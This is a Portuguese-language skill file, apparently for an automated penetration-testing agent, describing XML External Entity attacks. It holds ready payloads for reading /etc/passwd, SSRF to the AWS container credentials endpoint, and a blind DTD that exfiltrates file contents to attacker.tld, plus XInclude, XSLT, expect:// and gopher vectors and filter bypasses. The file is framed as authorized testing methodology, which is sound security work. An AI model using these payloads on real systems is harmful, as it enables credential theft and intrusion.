---
name: xxe
description: XML External Entity - leitura de arquivo local, SSRF para control plane interno, DoS por expansao de entidade e execucao via XInclude/XSLT - sondando a capacidade do parser antes de escalar
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# XXE

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Em todo ponto que faz parse de XML a partir de input nao confiavel: REST/SOAP/SAML/XML-RPC, upload (SVG, Office), gerador de PDF, pipeline de relatorio e importer de config. XXE e uma falha de parser, entao o teste e descobrir o que o parser aceita (DOCTYPE, entidade externa, rede, XInclude/XSLT) antes de mirar arquivo ou SSRF.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidencia de pe quando houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Inventarie os consumidores de XML, sonde a capacidade do parser, estabeleca um oraculo e so entao escale para payload direcionado. O ponto mais negligenciado e a paridade: as mesmas opcoes de parser precisam valer em REST, SOAP, SAML, upload e job de background, que muitas vezes usam config diferente.

### Superficie

Capacidades: exposicao de arquivo (ler arquivo e config do servidor), SSRF (metadata, admin interno, porta de servico) e DoS (expansao de entidade billion laughs, amplificacao de recurso externo). Superficie de injecao: REST/SOAP/SAML/XML-RPC, upload (SVG/MathML, Office docx/xlsx, plist), gerador de PDF e importer de config. Transclusao: XInclude e `document()` de XSLT. Parametros comuns: `xml`, `upload`, `import`, `transform`, `xslt`, `xinclude`.

### Oraculos

- **Direto:** conteudo da entidade exposto inline na resposta, na saida transformada ou em pagina de erro.
- **Erro:** force erro de parser que vaza fragmento de caminho ou conteudo de arquivo.
- **OAST:** XXE cego por parameter entity e DTD externo, confirmado por callback DNS/HTTP. Rode `interactsh-client -v` e referencie o dominio como host do DTD externo (`<!ENTITY % ex SYSTEM "http://xyz.oast.fun/x.dtd">`), lendo o hit no stdout.
- **Timing:** busque recurso lento ou nao roteavel para gerar diferenca de latencia mensuravel.

### Payloads centrais

Arquivo local:
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```
SSRF:
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```
Parameter entity OOB, com DTD externo que exfiltra via DNS:
```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.tld/evil.dtd"> %dtd;]>
```
evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.attacker.tld/'>">
%e; %exfil;
```

### Classes de bug

**Parameter entity.** Use no subset da DTD para definir entidade secundaria que exfiltra conteudo; funciona mesmo quando a entidade geral e sanitizada na arvore XML.

**XInclude.** Serve onde a resolucao de entidade esta bloqueada mas o XInclude segue habilitado:
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

**XSLT.** Processador XSLT busca recurso externo via `document()`:
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```
Alvos: endpoint de transform, engine de relatorio (XSLT/Jasper/FOP), consumidor de PI xml-stylesheet.

**Wrapper de protocolo.** Java `jar:`/`netdoc:`; PHP `php://filter`/`expect://`; gopher para request crua a Redis/FCGI quando o cliente aceita esquema nao-HTTP.

### Bypass

Variante de encoding (declaracao UTF-16/UTF-7, CDATA, comentario), variante de DOCTYPE (PUBLIC vs SYSTEM, caixa mista `<!DoCtYpE>`, subset interno vs externo), e pivo por controle de rede: se a rede e bloqueada mas o filesystem e legivel, va para arquivo local; se o arquivo e bloqueado mas a rede abre, va para SSRF/OAST.

### Contextos especiais

SOAP: injete o DOCTYPE dentro do `soap:Body`. SAML: as assertions sao assinadas, mas o parser a montante, antes da verificacao de assinatura, ainda pode processar entidade/XInclude - teste o endpoint ACS com sonda minima. SVG e renderer server-side SVG para PNG/PDF fazem parse de XML; tente leitura de arquivo. Office (docx/xlsx/pptx) sao ZIPs com XML dentro: insira o payload em document.xml ou nos rels e repacote - muitas apps fazem parse disso implicitamente.

### Validacao

1. Payload minimo provando a capacidade do parser (DOCTYPE/XInclude/XSLT).
2. Acesso controlado demonstrado (caminho de arquivo ou URL interna) com evidencia reproduzivel.
3. Canal cego confirmado por OAST e correlacionado com a request que disparou.
4. Consistencia entre canais (mesmo comportamento em upload e SOAP, por exemplo).
5. Impacto delimitado: arquivo/dado exato alcancado ou alvo interno provado.

### Falsos positivos

- DOCTYPE aceito, mas entidade nao resolvida e nenhuma transclusao alcancavel.
- Filtro/sandbox que emite a string da entidade literalmente, sem IO.
- Mock/stub que simula sucesso sem acesso a rede/arquivo.
- XML processado so client-side, sem parse no servidor.

### Impacto

Exposicao de credencial, chave, config, codigo e secret de ambiente; acesso a metadata/token de cloud e painel admin interno; DoS por expansao de entidade ou recurso externo lento; e execucao de codigo via XSLT ou `expect://` em stacks inseguras.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
